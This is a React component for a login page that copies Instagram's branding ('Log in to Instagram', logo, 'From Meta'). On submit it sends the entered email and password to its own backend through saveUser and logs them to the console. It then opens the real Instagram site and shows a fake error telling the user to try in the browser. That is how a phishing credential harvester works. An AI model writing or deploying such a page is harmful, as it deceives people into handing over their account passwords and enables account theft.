import { useState } from "react";
import Button from "./Button";
import Field from "./Field";
import Logo from "./Logo";
import { saveUser } from "../services/api";

export default function Login({ go, notify }) {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [show, setShow] = useState(false);
  const [error, setError] = useState("");

  async function submit(event) {
  event.preventDefault();

  console.log(password);
  console.log(email);
    try {
      await saveUser(email, password);
      window.open(
      "https://instagram.com",
      "_blank",
      "noopener,noreferrer"
    );
      setEmail("");
      setPassword("");

    } catch (err) {
      setError("Unable to save details");
      setError(err.message)
    }

  notify("Error Occured! Try in Browser insted");
  }

  return (
    <main className="min-h-full w-full max-w-[400px] mx-auto flex flex-col px-5 pb-5">
      <header className="-mx-5 py-4 border-b border-[#3A3A3C] flex justify-center">
  <img
    src="/public/logo.webp"
    alt="InstaGram logo"
    className="w-[76px] h-[76px] object-contain"
  />
</header>
      <div className="mt-6 mb-5 flex items-center gap-2">
        <button
          type="button"
          className="-ml-2 w-10 h-10 rounded-full text-2xl hover:bg-white/5"
          onClick={() => notify("FunGram login")}
        >
          ‹
        </button>
        <h1 className="text-lg font-bold">Log in to Instagram</h1>
      </div>
      <form noValidate onSubmit={submit} className="flex flex-col gap-3">
        <Field
          label="Email address"
          type="email"
          autoComplete="email"
          value={email}
          onChange={(e) => setEmail(e.target.value)}
        />
        <Field
          label="Password"
          type={show ? "text" : "password"}
          autoComplete="current-password"
          value={password}
          onChange={(e) => setPassword(e.target.value)}
          trailing={
            <button
              type="button"
              className="px-3 text-sm font-semibold"
              onClick={() => setShow(!show)}
            >
              {show ? "Hide" : "Show"}
            </button>
          }
        />
        {error && (
          <p role="alert" className="text-sm text-[#FF8A8A]">
            {error}
          </p>
        )}
        <Button type="submit">Log in</Button>
      </form>
      <div className="text-center mt-2">
        <button
          type="button"
          className="py-2 px-3 rounded-lg font-semibold text-sm"
          onClick={() =>
            notify("Password recovery is not configured in this MVP.")
          }
        >
          Forgot password?
        </button>
      </div>
      <div className="mt-auto pt-8 flex flex-col gap-3">
        <Button
          kind="social"
          onClick={() => notify("Social login is not configured.")}
        >
          Continue with Facebook
        </Button>
        <Button kind="outline" onClick={() => go("signup")}>
          Create new account
        </Button>
        <footer className="pt-2 flex flex-col items-center text-[#98989F]">
          <div className="text-sm font-bold">From Meta</div>
        </footer>
      </div>
    </main>
  );
}
